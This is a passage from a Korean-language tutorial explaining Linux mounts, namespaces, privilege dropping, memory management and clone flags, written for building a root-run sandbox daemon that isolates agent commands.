이 때문에 inode 번호만으로는 파일을 구분할 수 없음. 번호는 파일 시스템 안에서만 고유하기 때문임. 예를 들어 ext4의 루트는 어느 디스크든 inode 2번임. `/data`에 다른 ext4가 붙어 있으면 `/data`의 `.`과 `..`이 둘 다 inode 2임. `pwd`를 구현할 때 inode만 비교하면 여기를 진짜 루트로 착각함. 정확히 하려면 `stat`의 장치 번호(`st_dev`)까지 함께 비교해야 함.

### 가려짐과 이미 열린 파일

마운트는 **앞으로의 경로 탐색**만 바꿈. 이미 찾아 둔 것에는 영향이 없음.

| 상황 | 결과 | 이유 |
|---|---|---|
| `/mnt/a.txt`를 연 뒤 `/mnt`에 마운트 | 기존 fd로 계속 읽힘 | fd는 경로가 아니라 파일을 직접 가리킴 |
| 마운트 후 `open("/mnt/a.txt")` | 새 파일 시스템에서 찾음. 없으면 실패 | 경로 탐색이 갈아타기 때문임 |
| 작업 디렉터리가 `/mnt`인 셸에서 `ls` | 가려진 옛 내용이 보임 | cwd는 옛 디렉터리를 그대로 가리킴 |
| 같은 자리에 두 번 마운트 | 마지막 것만 보임 | 겹쳐 쌓임. unmount하면 아래가 다시 보임 |

### 마운트 표 읽기: mountinfo

`findmnt`는 `/proc/self/mountinfo`를 보기 좋게 출력한 것임. 원본 한 줄은 이렇게 생겼음. 필드 구조를 보이기 위한 **예시**임.

```text
29 1 259:2 / / rw,relatime shared:1 - ext4 /dev/nvme0n1p2 rw
│  │  │    │ │  │          │        │  │    │              └ 파일 시스템 전체의 옵션
│  │  │    │ │  │          │        │  │    └ 소스
│  │  │    │ │  │          │        │  └ 파일 시스템 종류
│  │  │    │ │  │          │        └ 구분자
│  │  │    │ │  │          └ 전파 설정 (뒤에서 설명)
│  │  │    │ │  └ 이 마운트의 옵션
│  │  │    │ └ 마운트 지점
│  │  │    └ 파일 시스템 안에서 어디를 붙였는가 (bind면 / 가 아닐 수 있음)
│  │  └ 장치 번호 (major:minor)
│  └ 부모 마운트 ID
└ 이 마운트의 ID
```

표는 "ID"와 "부모 ID"로 이어지는 **트리**임. `259:2`는 앞서 본 `dev=66306`과 같은 값임. `259 × 256 + 2 = 66306`임.

옵션이 두 곳에 있는 이유는 커널이 다음을 구분하기 때문임.

```text
파일 시스템 (super_block)      실제 ext4 하나. 내용과 상태를 가짐
    ▲        ▲
    │        │ 여러 개가 같은 파일 시스템을 가리킬 수 있음
마운트 A    마운트 B            "어디에, 어떤 옵션으로 붙였는가"
 /usr      /tmp/root/usr
```

파일 시스템은 하나인데 붙은 자리는 여럿일 수 있음. 그래서 같은 파일을 한 경로에서는 쓸 수 있고 다른 경로에서는 읽기만 하게 만들 수 있음. 샌드박스가 이것을 이용함.

### 마운트 표는 누가 가지는가

마운트 표는 프로세스 하나의 소유물이 아니라 **mount namespace**라는 커널 객체임. 프로세스는 그 객체를 가리킴. namespace 자체는 7장에서 자세히 다루고, 여기서는 마운트에 필요한 만큼만 봄.

```text
일반 프로세스 A ─┐
일반 프로세스 B ─┼──▶ mount namespace 1 ──▶ 마운트 트리 (/, /proc, /run ...)
셸              ─┘

샌드박스 ────────────▶ mount namespace 2 ──▶ 다른 마운트 트리 (tmpfs 루트 ...)
```

- **평소에는 모두 같음.** `fork`한 자식은 부모의 namespace를 공유함. 그래서 부팅 때 만들어진 namespace 하나를 거의 모든 프로세스가 함께 씀. 한 프로세스가 마운트하면 같은 namespace의 프로세스 전부에게 바로 보임.
- **의도적으로 나눌 수 있음.** `clone`이나 `unshare`에 `CLONE_NEWNS`를 주면 새 namespace를 받음. 이후의 마운트 변경은 원칙적으로 서로 보이지 않음. 예외는 뒤의 전파임.
- **`exec`해도 유지됨.** 그래서 마운트를 꾸민 뒤 `exec`하면 사용자 프로그램은 처음부터 꾸며진 트리를 봄.

`/proc/<PID>/mountinfo`가 프로세스별로 있는 것은 "그 프로세스가 속한 namespace의 표를 보여 주는 창구"이기 때문임. 프로세스마다 표가 따로 있다는 뜻이 아님. 자기가 속한 namespace는 `readlink /proc/self/ns/mnt`로 확인함. 번호가 같으면 같은 표를 쓰는 것임.

**새 namespace가 복사하는 것은 표뿐임.** 파일을 복사하지 않음. 그래서 새 namespace에서 같은 ext4의 파일을 고치면 바깥에서도 바뀐 내용이 보임.

```text
namespace 1의 표 ──▶ / ──┐
                         ├──▶ 같은 ext4 (같은 파일들)
namespace 2의 표 ──▶ / ──┘
```

샌드박스에 namespace만으로 부족한 이유가 이것임. 호스트 파일이 그대로 보이고 쓰기도 되므로, 트리를 새로 조립해 `chroot`(9장)로 옮기고, 쓰기는 프로젝트 사본(10장)에 가둠.

> **[변경]** 기존: `pivot_root`로 옮기고 overlayfs로 가둠.

### 부팅할 때는 누가 붙이는가

처음부터 표가 있는 것은 아님.

```text
1. 커널이 initramfs(메모리에 올린 임시 루트)로 시작함
2. 진짜 루트(VM에서는 /dev/nvme0n1p2의 ext4)를 찾아 붙이고 / 로 전환함
3. /proc, /sys, /dev, /run 등을 붙임
4. systemd가 /etc/fstab과 자체 설정에 따라 나머지를 붙임
```

**`/etc/fstab`** 은 "부팅 때 무엇을 어디에 어떤 옵션으로 붙일지" 적은 파일임. 한 줄의 형식을 보이는 **예시**임.

```text
# 무엇을             어디에   종류   옵션      dump  fsck 순서
/dev/nvme0n1p2      /        ext4   defaults  0     1
```

`/proc`처럼 부팅 중 자동으로 붙는 것은 fstab에 없어도 표에는 있음.

### mount() 시스템 콜

```c
int mount(const char *source,    // 무엇을
          const char *target,    // 어디에
          const char *fstype,    // 어떤 종류로
          unsigned long flags,   // 어떤 옵션으로
          const void *data);     // 종류별 추가 옵션
```

`spike.c`의 실제 호출을 읽어 봄.

```c
mount("tmpfs", c->root, "tmpfs", MS_NOSUID | MS_NODEV, "size=16m,mode=755");
```

"tmpfs를 `c->root`에 붙여라. 크기는 16MB이고, setuid와 장치 파일은 금지"라는 뜻임.

명령어로 쓰면 이렇게 됨. `-o`의 내용이 공통 옵션은 `flags`로, 종류별 옵션은 `data`로 나뉘어 들어감.

```sh
mount -t tmpfs -o nosuid,nodev,size=16m,mode=755 tmpfs /some/dir
```

`source`의 뜻은 종류마다 다름.

| 상황 | `source` | `fstype` | 뜻 |
|---|---|---|---|
| ext4 | `/dev/nvme0n1p2` | `"ext4"` | 이 장치의 내용을 해석 |
| tmpfs, proc | `"tmpfs"`, `"proc"` | `"tmpfs"`, `"proc"` | 장치가 없어 아무 이름이나 됨. 표의 SOURCE 칸에 적힐 뿐임 |
| bind mount | 원본 경로 | `NULL` | 이 경로를 다른 곳에도 보여 줌 |
| remount, 전파 변경 | `NULL` | `NULL` | 새로 붙이지 않고 기존 마운트를 수정 |

`mount()`는 `CAP_SYS_ADMIN` 권한이 필요함(5장). 일반 사용자가 트리를 바꿀 수 있다면 `/etc/passwd` 자리에 가짜 파일을 덮어 setuid 프로그램을 속일 수 있기 때문임.

### 마운트 옵션 플래그

| 플래그 | 뜻 | 왜 쓰는가 |
|---|---|---|
| `MS_RDONLY` | 읽기 전용 | 수정 금지 |
| `MS_NOSUID` | setuid 비트 무시 | 안쪽에서 root가 되는 길을 막음 (5장) |
| `MS_NODEV` | 장치 파일 사용 금지 | 디스크를 직접 여는 것을 막음 |
| `MS_NOEXEC` | 실행 금지 | 이 위치의 파일 실행을 막음 |
| `MS_BIND` | bind mount | 아래 설명 |
| `MS_REC` | 하위 마운트까지 재귀적으로 | |
| `MS_REMOUNT` | 이미 있는 마운트의 옵션 변경 | |
| `MS_PRIVATE` | 전파 끊기 | 아래 설명 |

### unmount: 떼기

```c
umount2("/mnt", 0);              // 일반적인 떼기
umount2("/mnt", MNT_DETACH);     // 지연 떼기
```

사용 중이면 일반 떼기는 `EBUSY`로 실패함. 그 파일 시스템의 파일이 열려 있거나 어떤 프로세스의 작업 디렉터리가 그 안에 있는 경우임. `MNT_DETACH`는 트리에서 먼저 떼고, 정리는 마지막 사용자가 떠난 뒤에 함(9장).

프로세스가 전부 끝나면 namespace도 사라지고 그 안의 마운트도 자동으로 정리됨. 그래서 샌드박스는 `umount`를 하나씩 부르지 않아도 됨.

### bind mount: 디렉터리를 다른 곳에 또 보여 주기

보통 마운트는 "파일 시스템 전체"를 붙임. **bind mount**는 **이미 있는 디렉터리를 다른 위치에도 보이게** 붙임.

```sh
mount --bind /usr /tmp/root/usr
```

복사가 아님. 같은 파일을 가리키는 두 번째 창구임. 샌드박스는 호스트의 `/usr`를 bind해서 gcc, python을 빌려 씀. 그래서 이미지가 필요 없고 디스크도 안 먹음.

보통 마운트와의 차이는 이렇게 정리됨.

| | 보통 마운트 | bind mount |
|---|---|---|
| 붙이는 것 | 파일 시스템의 루트 | 이미 트리에 있는 디렉터리나 파일 |
| 파일 시스템 | 없던 것을 새로 올림 | 있는 것을 재사용 |
| 표의 FSTYPE | tmpfs 등 | 원본과 같음 (예: ext4) |

**`MS_REC`가 없으면 하위 마운트는 따라오지 않음.** bind는 그 마운트 하나만 붙임. 예를 들어 `mount --bind / /a`를 하면 `/a/proc`은 빈 디렉터리임. `/proc`은 ext4의 내용이 아니라 그 위에 따로 붙어 있었기 때문임. 하위까지 가져오려면 `MS_REC`(`mount --rbind`)를 씀.

주의할 함정이 있음. `MS_BIND | MS_RDONLY`를 한 번에 줘도 읽기 전용이 **안 됨**. 커널이 bind할 때 다른 옵션을 무시하기 때문임. 그래서 `spike.c`의 `robind()`는 두 번 부름.

```c
mount(src, dst, NULL, MS_BIND | MS_REC, NULL);                  // 1. 붙임
mount(NULL, dst, NULL, MS_REMOUNT | MS_BIND | MS_RDONLY | ..., NULL); // 2. 옵션 변경
```

명세서의 "bind mount는 호출 한 번으로 읽기 전용이 되지 않는다"가 이 뜻임.

remount에는 함정이 셋 더 있음.

- **`MS_REMOUNT`에 `MS_BIND`를 빼면 안 됨.** `MS_BIND`가 있어야 **이 마운트의 옵션만** 바꿈. 없으면 **파일 시스템 전체**의 옵션을 바꾸려 함. 호스트의 ext4까지 읽기 전용으로 만들려 시도하게 됨.
- **옵션은 덧붙는 게 아니라 다시 지정됨.** `MS_NOSUID`를 빼고 remount하면 그 옵션이 해제됨. 그래서 `robind()`의 2번 줄에 필요한 옵션을 전부 적음.
- **remount는 하위 마운트에 적용되지 않음.** 1번 줄의 `MS_REC`로 하위 마운트를 가져왔어도, 2번 줄은 맨 위 마운트만 읽기 전용으로 만듦. 하위 마운트가 있는 경로를 bind한다면 각각 remount해야 함.

bind는 파일 하나에도 쓸 수 있음. `/etc/passwd`만 빌려 오는 `bindfile()`이 그 예임.

### tmpfs: 메모리에 저장하는 파일 시스템

**tmpfs**는 파일을 디스크가 아니라 메모리에 저장하는 파일 시스템임.

- 매우 빠름.
- 재부팅하거나 마지막 마운트가 떼어지면 내용이 **사라짐**. bind 등으로 다른 자리에 붙어 있으면 남아 있음.
- `size=`로 상한을 줄 수 있음.
- 쓴 만큼 메모리를 사용함. 메모리가 부족하면 스왑으로 내려갈 수 있음(6장).

네가 이미 쓰고 있었음. `who`가 읽는 `/var/run/utmp`는 사실 tmpfs 위에 있음. VM 실제 출력임.

```text
lrwxrwxrwx 1 root root 4 ... /var/run -> /run

Filesystem  Type   1K-blocks  Used  Available  Use%  Mounted on
tmpfs       tmpfs     398724  2260     396464    1%  /run
```

그래서 로그인 기록이 재부팅하면 사라짐. "지금 로그인한 사람"은 재부팅 뒤에 의미가 없으니 잘 맞는 설계임.

샌드박스가 tmpfs를 쓰는 이유는 셋임.

1. 새 루트를 디스크에 만들 필요가 없음. VM 디스크 여유가 1.4GB뿐임.
2. 샌드박스가 끝나면 **자동으로 사라져** 청소가 필요 없음. 프로토타입의 "남은 임시 루트 0개"가 이 덕분임.
3. 조립이 끝나면 tmpfs 루트를 통째로 읽기 전용으로 다시 마운트할 수 있음(9장). **[변경]** 기존: `pivot_root`가 새 루트를 마운트 지점으로 요구해서였음.

### 장치 파일

`/dev/null`도 파일 형태의 커널 창구임. 실제 출력임.

```text
crw-rw-rw- 1 root root 1, 3 ... /dev/null
crw-rw-rw- 1 root root 1, 5 ... /dev/zero
crw-rw-rw- 1 root root 1, 9 ... /dev/urandom
```

맨 앞 `c`는 **문자 장치(character device)** 임. 파일 크기 자리의 `1, 3`은 장치 번호(major 1, minor 3)임. 어떤 드라이버가 담당하는지 나타냄. 샌드박스는 `/dev` 전체가 아니라 이 네 개만 보여 줌. 디스크 장치가 보이면 파일 시스템을 우회해 읽을 수 있기 때문임. 번호 **0, 0** 문자 장치는 10장에서 특별한 의미로 나옴.

### 심볼릭 링크

**심볼릭 링크(symlink)** 는 다른 경로를 적어 둔 작은 파일임. `ln -s`로 만듦.

```text
/bin  -> usr/bin
/lib  -> usr/lib
/sbin -> usr/sbin      ← VM 실제 출력
```

샌드박스도 같은 링크를 만들어야 프로그램이 동작함. 예를 들어 `ls`는 실행될 때 `/lib/ld-linux-aarch64.so.1`을 찾음. 이것이 공유 라이브러리를 연결해 주는 로더임. 그래서 `/etc/ld.so.cache`(라이브러리 위치 목록)도 함께 빌려 옴. `/etc` 전체를 안 주고 이것과 `passwd`, `group`만 주는 이유는 나머지 파일에 비밀이 있을 수 있기 때문임.

### 마운트 전파: shared와 private

위 표에서 PROPAGATION이 전부 `shared`였음. **전파(propagation)** 는 "한 곳의 마운트 변화를 다른 곳에 복제할 것인가"임.

namespace를 나누면 표가 완전히 독립될 것 같지만 그렇지 않음. 전파가 필요한 상황이 있기 때문임. 예를 들어 서비스가 자기 namespace에서 돌고 있어도, USB를 새로 꽂으면 거기서도 보이게 만들 수 있어야 함.

| 종류 | mountinfo 표시 | 바깥 → 안 | 안 → 바깥 | 플래그 |
|---|---|---|---|---|
| shared | `shared:N` | 전파됨 | 전파됨 | `MS_SHARED` |
| slave | `master:N` | 전파됨 | 안 됨 | `MS_SLAVE` |
| private | 표시 없음 | 안 됨 | 안 됨 | `MS_PRIVATE` |

shared 마운트의 사본은 원본과 **같은 그룹(peer group)** 에 들어감. `shared:N`의 N이 그룹 번호임. 그래서 namespace를 복사해도 양쪽이 연결된 채로 남음.

```text
호스트 표                          샌드박스 표 (복사본)
/ (shared:1)  ◀── 같은 그룹 ──▶    / (shared:1)
                                    └ /mnt에 tmpfs 마운트
 └ /mnt에 같은 tmpfs가 나타남  ◀───── 전파
```

커널의 기본값은 private이지만, systemd가 부팅 때 전부 shared로 바꿔 둠. 샌드박스가 그대로 마운트하면 두 가지 문제가 생김.

1. 안쪽의 마운트가 바깥 호스트에 새어 나감. 반대로 호스트의 새 마운트도 안으로 들어옴.
2. 안쪽에서 `umount`하면 호스트의 마운트까지 떨어질 수 있음. **[변경]** 기존: `pivot_root`가 `EINVAL`로 실패함.

그래서 새 namespace에 들어간 뒤 첫 동작이 이것임.

```c
mount(NULL, "/", NULL, MS_REC | MS_PRIVATE, NULL);
```

"`/`부터 아래 전부 private로 바꿔라"임. 명세서의 "마운트 전파를 MS_PRIVATE로 바꾼다"가 이 줄임.

- **`MS_REC`가 필요한 이유**: 없으면 `/` 마운트 하나만 바뀌고 `/proc`, `/run` 등은 shared로 남음.
- **호스트에 영향이 없는 이유**: 호출한 프로세스의 namespace 표만 바꿈. 호스트 표는 여전히 shared임.
- **순서가 중요한 이유**: 다른 마운트보다 먼저 해야 함. 먼저 마운트하면 이미 호스트로 전파된 뒤임.

`unshare` 명령은 기본으로 이 작업을 대신 해 줌. `clone`이나 `unshare()` 시스템 콜은 해 주지 않음. 그래서 터미널 실험에서는 없던 문제가 C 코드에서 나타날 수 있음.

### 트레이드오프

마운트는 파일을 복사하지 않으니 비용이 거의 없고 어떤 파일 시스템이든 한 트리에 합칠 수 있음. 대신 경로만 봐서는 데이터가 어디 있는지 알 수 없음. `/run/x`는 재부팅하면 사라지고 `/home/x`는 남는다는 사실은 표를 봐야 알 수 있음. 위치를 모르겠으면 `findmnt -T <경로>`나 `df -T <경로>`로 확인함.

저장 위치별로 얻고 잃는 것도 다름.

| | ext4 | tmpfs | proc, sysfs |
|---|---|---|---|
| 얻는 것 | 재부팅 후에도 유지 | 빠르고 자동으로 사라짐 | 커널 상태를 파일로 다룸 |
| 잃는 것 | 메모리보다 느림 | RAM을 쓰고 재부팅하면 사라짐 | 일반 데이터를 저장할 수 없음 |

bind mount는 복사가 없어 빠르지만 원본을 공유함. 그래서 읽기 전용이 필수임. 쓰기를 허용하면서 원본을 지키려고, 축소판은 프로젝트를 먼저 복사하고 그 사본을 bind함(10장).

> **[변경]** 기존: 복사 없이 격리하는 overlayfs(10장)를 썼음.

---

## 5장. 권한: uid, capability, setuid

> 풀리는 말: "root 데몬", "uid를 내린다", "no_new_privs", "user namespace", "AppArmor"

### uid와 root

프로세스는 `cred`에 **uid**(사용자 번호)와 **gid**(그룹 번호)를 가짐. 파일에는 주인과 `rwx` 권한이 있고, 커널은 `open` 때 이 둘을 비교함. `ls -l`에서 본 그 정보임. `kangmin`은 uid 1000이고 **root는 uid 0**임.

`/etc/shadow`(비밀번호 해시 파일)는 이래서 일반 사용자가 못 읽음.

```text
-rw-r----- 1 root shadow 1359 ... /etc/shadow
```

### capability: root 권한을 쪼갠 것

전통적으로 root는 뭐든 다 할 수 있음. 그런데 웹 서버가 80번 포트 하나를 열려고 모든 권한을 가질 필요는 없음. 그래서 리눅스는 root의 능력을 **capability** 40여 개로 쪼갬.

| capability | 할 수 있는 일 |
|---|---|
| `CAP_SYS_ADMIN` | mount, namespace 생성 등 |
| `CAP_NET_ADMIN` | 네트워크 설정 |
| `CAP_SYS_PTRACE` | 다른 프로세스 검사 |
| `CAP_SETUID` | uid 변경 |

`/proc/self/status`의 `CapEff`가 현재 유효한 capability 비트임. `kangmin`의 프로세스는 `0000000000000000`이었으니 하나도 없음.

샌드박스 생성에는 mount가 필요하니 root급 권한이 필요함. 그래서 데몬 `sbxd`를 root로 실행함.

### 권한 내리기

샌드박스 설정이 끝난 뒤 사용자 명령은 root로 실행하면 안 됨. `exec` 전에 내림.

```c
setgroups(0, NULL);                   // 추가 그룹 제거
setresgid(c->gid, c->gid, c->gid);    // gid를 요청자로
setresuid(c->uid, c->uid, c->uid);    // uid를 요청자로
```

**순서가 중요함.** `setresuid`를 먼저 하면 일반 사용자가 되어 gid를 바꿀 권한이 사라짐. uid가 0에서 0이 아닌 값으로 바뀌면 커널이 capability도 함께 지움. 함수 이름의 `res`는 real, effective, saved 세 uid를 다 바꾼다는 뜻임. 하나라도 0이 남으면 root로 돌아갈 수 있기 때문임.

### setuid 비트와 no_new_privs

그런데 일반 사용자가 `sudo`를 실행하면 왜 root가 되는가. 실제 출력을 보면 소유자 실행 권한 자리가 `s`임.

```text
-rwsr-xr-x 1 root root 335120 ... /usr/bin/sudo
-rwsr-xr-x 1 root root  72056 ... /usr/bin/passwd
```

이것이 **setuid 비트**임. `exec`할 때 파일 주인(root) 권한으로 실행됨.

샌드박스는 `/usr`를 빌려 오므로 **`/usr/bin/sudo`가 안에 보임**. 그러면 권한을 내린 명령이 `exec`으로 다시 root가 될 위험이 있음. 막는 장치가 두 겹임.

1. `/usr`를 `MS_NOSUID`로 마운트: 커널이 s 비트를 무시함.
2. `prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0)`: 이 프로세스와 자손은 **`exec`로 권한이 늘어날 수 없음**. 되돌릴 수도 없음.

`/proc/self/status`의 `NoNewPrivs` 줄이 이 상태임. 축소판은 seccomp이 없으므로 이 두 겹이 setuid 프로그램을 막는 장치의 전부임. **[변경]** 기존: 2번은 seccomp 필터 설치의 필수 조건이기도 했음.

### user namespace와 AppArmor

**user namespace**는 "안에서는 root, 밖에서는 일반 사용자"를 만드는 기능임. 일반 사용자도 root 없이 샌드박스를 만들 수 있어서 Podman이나 Chrome이 씀.

그런데 위험함. 안에서 capability를 얻으면 평소에 일반 사용자가 못 부르던 커널 기능을 부를 수 있어, 커널 버그가 공격에 노출되는 면이 크게 늘어남. 그래서 Ubuntu 24.04부터 **AppArmor**(프로그램별 행동을 제한하는 리눅스 보안 모듈)로 이것을 제한함. VM 실제 출력임.

```text
$ cat /proc/sys/kernel/apparmor_restrict_unprivileged_userns
1
$ unshare -Ur id
unshare: write failed /proc/self/uid_map: Operation not permitted
```

명세서의 "권한: 해결 가능. root 데몬을 쓰면 이 문제를 피한다"가 이 내용임. sbx는 user namespace를 쓰지 않고, 오히려 안쪽에서 만들지 못하게 막음. 프로토타입 실험에서 필터 없이는 권한을 내린 명령도 `CLONE_NEWUSER`로 새 user namespace 생성에 성공했기 때문임.

> **[변경] [보완]** 기존: 이것을 seccomp으로 막음. → 지금: 커널 규칙으로 막음. chroot 상태인 프로세스가 `CLONE_NEWUSER`를 요청하면 커널이 `EPERM`을 돌려줌(Linux 3.9부터). 프로토타입은 `pivot_root`를 써서 이 규칙에 걸리지 않았음. 자세한 내용은 11장.

### 트레이드오프

root 데몬은 구현이 단순하지만, 데몬에 버그가 있으면 샌드박스 전체가 무너짐. 그래서 명세서가 데몬 규칙을 길게 적음(13장).

---

## 6장. 메모리: 가상 메모리, 스왑, OOM

> 풀리는 말: "OOM", "RSS", "페이지", "스왑", "memory.swap.max=0이 없으면 스왑으로 빠진다"

### 오개념부터 고침

**"`malloc(200MB)`을 부르면 메모리 200MB가 사라진다"** 는 틀렸음. VM에서 200MB를 할당한 뒤 사용량을 재 본 실제 출력임.

```text
                 VmSize        VmRSS
시작             19,892 kB     8,656 kB
200MB 할당 직후  224,692 kB     8,784 kB   ← 거의 그대로
전부 써 본 뒤    224,692 kB   213,584 kB   ← 이제 늘어남
```

할당과 사용이 다름. 왜 이렇게 되어 있는가.

### 가상 메모리

프로세스가 C에서 보는 주소는 RAM의 실제 위치가 아님. 프로세스마다 자기 전용 주소 공간이 있고, 커널과 CPU가 **페이지(page)** 단위로 실제 RAM에 연결해 줌. VM의 페이지 크기는 실제로 4096바이트임.

```text
프로세스 A 주소           실제 RAM 칸
  0x1000  ───────────▶   칸 512
  0x2000  ───────────▶   칸 87
  0x3000  ─ (아직 없음)

프로세스 B 주소
  0x1000  ───────────▶   칸 901   ← 같은 주소, 다른 칸
```

그래서 다른 프로세스의 메모리를 건드릴 수가 없음. 주소를 적을 방법 자체가 없음.

`malloc`이나 `mmap`은 "이 주소 범위를 쓸게"라고 **장부에 적기만** 함. 처음 그 주소를 쓰는 순간 CPU가 "연결이 없음"을 감지하고 커널로 넘어감. 이것이 **페이지 폴트(page fault)** 임. 커널은 그때 RAM 칸을 하나 내줌.

- **VmSize**: 장부에 적힌 크기
- **VmRSS**(Resident Set Size): 실제 RAM을 차지하는 크기

`fork`가 빠른 이유도 같음. 메모리를 복사하지 않고 같은 RAM 칸을 공유하다가 한쪽이 쓰는 순간 복사함. 이것이 **Copy-on-Write(COW)** 임. 기존 설계의 overlayfs도 같은 발상이었음. **[변경]** 축소판의 사본은 반대로 실행 전에 전부 복사함(10장).

### 스왑

RAM이 부족하면 커널은 한동안 안 쓴 페이지를 디스크로 내보냄. 그 공간이 **스왑(swap)** 임. VM에는 파일로 3.3GiB가 있음.

```text
               total    used    free    buff/cache   available
Mem:           3.8Gi    1.8Gi   647Mi   1.6Gi        2.0Gi
Swap:          3.3Gi    7.1Mi   3.3Gi
```

디스크는 RAM보다 훨씬 느려서, 스왑을 많이 쓰면 시스템이 거의 멈춘 듯해짐. `buff/cache`는 파일을 캐시한 RAM(**페이지 캐시**)이고, 필요하면 비울 수 있음. 그래서 `free`가 647MiB여도 `available`이 2.0GiB임.

### OOM

RAM도 스왑도 모자라면 어떻게 되는가. 커널은 약속을 지킬 수 없음. 이미 "써도 된다"고 장부에 적어 줬는데 실제 칸이 없음.

이 상황이 **OOM(Out Of Memory)** 임. 커널의 **OOM killer**가 프로세스를 골라 SIGKILL로 죽여 메모리를 확보함.

```text
메모리 사용 증가 → 캐시 비우기 → 스왑으로 내보내기 → 그래도 부족 → OOM killer
```

종료는 SIGKILL이라 프로그램이 막을 수 없음. 이 OOM이 시스템 전체에서 일어나면 관계없는 프로세스가 죽을 수 있음. 그래서 **8장의 cgroup이 범위를 묶음 안으로 좁힘.**

### 명세서 연결

- 스왑이 있는 VM에서 `memory.max`만 걸면 프로세스가 죽지 않고 스왑으로 빠져나갈 수 있음. 그래서 `memory.swap.max=0`도 씀.
- tmpfs 파일도 메모리를 씀. 샌드박스 `/tmp`에 쓰는 양은 메모리 사용량으로 계산됨.
- ext4 디스크에 쓰는 양은 메모리가 아니므로 cgroup 메모리 한도로 막지 못함. 축소판의 프로젝트 사본도 ext4에 있으므로, 명세서 리스크의 "ext4 쓰기는 cgroup으로 막지 못한다"가 이 뜻임. **[변경]** 기존: "ext4 위 upper".

### mmap (축소판은 안 씀)

> **[변경]** 기존: TUI 로그 뷰어가 로그 파일을 `mmap`함. → 지금: `lseek`으로 위치를 옮겨 화면만큼 `read`함(13장).

**mmap**은 파일을 주소 공간에 연결하는 호출임. 내용을 읽어 오지 않고 장부에만 적고, 접근하는 페이지만 페이지 폴트로 올림. 화면에 보이는 64KB만 `read`하는 방식도 결과는 비슷하고, 수업(ch05)에서 배운 호출만 씀.

---

## 7장. clone과 namespace

> 풀리는 말: `clone(child_main, stack_top, CLONE_NEWPID|..., &cfg)`의 모든 인자, "PID 1인데 밖에서는 48213", "UTS", "IPC"

여기가 네가 제일 궁금해한 부분임.

### 문제

에이전트가 `ps`로 다른 프로세스를 보고, 네트워크로 밖과 통신하고, `hostname`을 바꿀 수 있음.

### 순진한 해법

`ps`와 `curl`을 지움? 1장에서 봤듯 시스템 콜은 직접 부를 수 있음. 프로그램이 아니라 **커널의 답**을 바꿔야 함.

### 핵심 통찰

> **커널의 표를 한 벌만 두지 말고 여러 벌 두고, 프로세스마다 어느 벌을 볼지 포인터로 정함.**

그 표 묶음 하나가 **namespace**임.

### 내부 구조

3장의 `task_struct`에 있던 `nsproxy` 포인터를 펼쳐 보면 이렇게 됨.

```text
task_struct
  └─ nsproxy ──▶ struct nsproxy
                   ├─ uts_ns              호스트 이름
                   ├─ ipc_ns              프로세스 간 통신 객체
                   ├─ mnt_ns              마운트 표
                   ├─ pid_ns_for_children PID 표
                   ├─ net_ns              네트워크 장치, 라우팅, 포트
                   └─ cgroup_ns           cgroup 경로 보기
```

평소 모든 프로세스의 `nsproxy`는 같은 표를 가리킴. 샌드박스 자식만 다른 표를 가리키게 함.

```text
일반 프로세스 ──▶ nsproxy A ──▶ PID 표 A, 마운트 표 A, 네트워크 A
일반 프로세스 ──▶ nsproxy A
샌드박스      ──▶ nsproxy B ──▶ PID 표 B, 마운트 표 B, 네트워크 B
```

커널의 시스템 콜 처리 코드는 전역 변수 대신 "현재 프로세스의 `nsproxy`"를 거쳐 표를 찾음. 그래서 같은 시스템 콜인데 프로세스마다 답이 달라짐.

`/proc/self/ns/`에서 이 포인터가 보임. VM 실제 출력임.

```text
ipc -> ipc:[4026531839]
mnt -> mnt:[4026531832]
net -> net:[4026531833]
pid -> pid:[4026531836]
uts -> uts:[4026531838]
```

대괄호 숫자가 namespace를 구별하는 번호임. 두 프로세스의 숫자가 같으면 같은 표를 보는 것임.

### clone은 어떻게 namespace를 넣는가

`clone`은 "`task_struct`의 각 포인터를 어떻게 처리할지" 플래그로 받는 `fork`임. 커널 안의 흐름은 이렇게 됨.

```text
clone(플래그)
 └─ copy_process()               task_struct 복사
     ├─ copy_files()             CLONE_FILES면 공유, 없으면 복사
     ├─ copy_fs()                CLONE_FS면 공유, 없으면 복사
     ├─ copy_mm()                CLONE_VM이면 공유, 없으면 COW
     └─ copy_namespaces()        CLONE_NEW* 가 없으면 부모 것을 공유
          └─ create_new_namespaces()
               ├─ CLONE_NEWNS  → 마운트 표를 복사해 새 표 생성
               ├─ CLONE_NEWUTS → 호스트 이름을 복사해 새 표 생성
               ├─ CLONE_NEWIPC → 빈 IPC 표 생성
               ├─ CLONE_NEWPID → 새 PID 표 생성
               └─ CLONE_NEWNET → 새 네트워크 생성 (lo만 있음)
```

정리하면 플래그 하나가 비트 하나이고, 커널은 `if (flags & CLONE_NEWNET) 새로 만들기; else 부모 것 공유;` 같은 분기를 수행함. 마법은 없음.

### 인자 하나씩 읽기

```c
size_t ssz = 1 << 20;
char *stk = malloc(ssz);
pid_t pid = clone(child_main, stk + ssz,
                  CLONE_NEWNS | CLONE_NEWPID | CLONE_NEWUTS |
                  CLONE_NEWIPC | CLONE_NEWNET | SIGCHLD, &c);
```

| 인자 | 뜻 |
|---|---|
| `child_main` | 자식이 실행할 함수. `fork`처럼 두 번 반환하지 않고 이 함수로 시작함 |
| `stk + ssz` | 자식이 쓸 스택의 **끝 주소**. 스택은 큰 주소에서 작은 주소로 자라기 때문임 |
| `CLONE_NEW*` | 새로 만들 namespace |
| `SIGCHLD` | namespace가 아님. 플래그의 하위 8비트는 "자식이 죽을 때 부모에게 보낼 시그널"임. 이게 있어야 `fork`처럼 `wait`로 받기 쉬움 |
| `&c` | `child_main`에 넘길 인자 |

`child_main`의 반환값이 자식의 종료 코드가 됨. `CLONE_VM`을 안 줬으므로 메모리는 `fork`처럼 복사본임. 그래서 자식은 `c`를 복사본으로 읽음.

### 네임스페이스 종류별 효과

| 플래그 | 이름 | 나뉘는 것 | 샌드박스 효과 |
|---|---|---|---|
| `CLONE_NEWPID` | PID | 프로세스 번호 | 안쪽은 자기 묶음만 보임 |
| `CLONE_NEWNS` | mount | 마운트 표 | 파일 트리를 바꿀 수 있음. 이름이 NS인 이유는 가장 먼저 생긴 namespace여서임 |
| `CLONE_NEWNET` | network | 네트워크 장치, 포트 | `lo`만 있어 외부 통신 불가 |
| `CLONE_NEWUTS` | UTS | 호스트 이름 | `sandbox`로 바꿔도 호스트 무관. UTS는 Unix Time-sharing System의 약자임 |
| `CLONE_NEWIPC` | IPC | System V 공유 메모리 등 | 호스트의 IPC 객체에 접근 불가 |
